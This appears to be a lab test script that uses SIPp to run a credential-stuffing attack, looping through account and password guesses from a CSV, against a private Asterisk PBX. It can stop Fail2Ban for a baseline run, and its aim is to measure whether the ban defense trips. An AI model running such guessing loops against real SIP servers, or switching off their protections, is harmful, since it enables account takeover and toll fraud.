#!/bin/sh
# MKZO Scenario C: multi-account credential-stuffing probe.
#
# Runs sipp-scenarios/register-auth-failure.xml once per (account;password)
# row in a CSV wordlist, trying several accounts and several guessed
# passwords against the private lab PBX over TLS. This is what the project
# plan calls "CSV utocnik;heslo;obet, vic uctu najednou": here the targeted
# account itself is the identity being guessed, so the CSV has two columns
# (account;password), not three - see sipp-scenarios/credentials.csv.
#
# SIPp's -au/-ap are read once per process start, so a single SIPp run
# cannot vary credentials per CSV row; this script instead launches one
# short SIPp process per row, which is also how a real credential-stuffing
# attack shapes its traffic (many short attempts, not one long session).
#
# Entirely local/offline: all traffic stays on the lab's Docker network
# (172.28.0.0/24), no Internet access is used or required.
#
# Usage:
#   sh tests/credential-stuffing.sh [csv_file] [target_host:port]
#
# Env vars:
#   DEFENSE=on|off   default "on" - leaves Fail2Ban running (expect an early
#                    ban: the "asterisk" jail trips after 5 failures/10min
#                    from one source). Set DEFENSE=off to stop Fail2Ban
#                    first and restart it afterward, for a baseline
#                    "without defense" comparison run.
#
# Requires: the attacker container built/running with its TLS client cert
# (see README section 5.4), and the pbx container built with Fail2Ban
# (README section 12).

set -eu

CSV="${1:-sipp-scenarios/credentials.csv}"
TARGET="${2:-172.28.0.10:5061}"
DEFENSE="${DEFENSE:-on}"
PBX_CONTAINER="${PBX_CONTAINER:-pbx}"
ATTACKER_CONTAINER="${ATTACKER_CONTAINER:-attacker}"
RESULTS_CSV="${RESULTS_CSV:-tests/results/credential-stuffing-$(date +%Y%m%d-%H%M%S).csv}"

mkdir -p "$(dirname "$RESULTS_CSV")"
echo "attempt;account;password;outcome;elapsed_ms" > "$RESULTS_CSV"

if [ "$DEFENSE" = "off" ]; then
    echo "[*] DEFENSE=off: stopping Fail2Ban in $PBX_CONTAINER for a baseline run"
    docker exec "$PBX_CONTAINER" fail2ban-client stop >/dev/null 2>&1 || true
    sleep 1
else
    echo "[*] DEFENSE=on: Fail2Ban stays active (expect a ban partway through)"
    # Make sure a leftover ban from a previous run doesn't block us immediately.
    docker exec "$PBX_CONTAINER" fail2ban-client set asterisk unbanip 172.28.0.20 >/dev/null 2>&1 || true
fi

attempt=0
banned_at=""

while IFS=';' read -r account password; do
    case "$account" in
        ''|'#'*) continue ;;
    esac
    attempt=$((attempt + 1))

    start_ms=$(date +%s%3N)
    if timeout 8 docker exec "$ATTACKER_CONTAINER" sipp \
        -sf /scenarios/register-auth-failure.xml "$TARGET" -t ln \
        -tls_cert /scenarios/attacker.crt -tls_key /scenarios/attacker.key \
        -s "$account" -au "$account" -ap "$password" \
        -m 1 -l 1 -recv_timeout 3000 >/tmp/cred-stuff-$$.log 2>&1
    then
        outcome="401-received"
    else
        # SIPp failed: either it got no response (connection likely dropped
        # by the firewall after a ban) or a real local error.
        if grep -qi "timeout\|no answer\|retransmission" /tmp/cred-stuff-$$.log 2>/dev/null; then
            outcome="no-response-likely-banned"
            [ -z "$banned_at" ] && banned_at="$attempt"
        else
            outcome="sipp-error"
        fi
    fi
    end_ms=$(date +%s%3N)
    elapsed=$((end_ms - start_ms))
    rm -f /tmp/cred-stuff-$$.log

    echo "  [$attempt] $account / $password -> $outcome (${elapsed}ms)"
    echo "$attempt;$account;$password;$outcome;$elapsed" >> "$RESULTS_CSV"
done < "$CSV"

echo
if [ "$DEFENSE" = "off" ]; then
    echo "[*] DEFENSE=off: Fail2Ban was stopped for this baseline run, so no jail status to show."
else
    echo "[*] Jail status after the run:"
    docker exec "$PBX_CONTAINER" fail2ban-client status asterisk 2>&1 || true
fi

if [ -n "$banned_at" ]; then
    echo "[*] First dropped/no-response attempt: #$banned_at (consistent with a ban partway through)"
fi

echo "[*] Clearing any test ban and restoring state"
docker exec "$PBX_CONTAINER" fail2ban-client set asterisk unbanip 172.28.0.20 >/dev/null 2>&1 || true
if [ "$DEFENSE" = "off" ]; then
    docker exec "$PBX_CONTAINER" fail2ban-client -x start >/dev/null 2>&1 || true
    echo "[*] Fail2Ban restarted"
fi

echo "[*] Results written to $RESULTS_CSV"
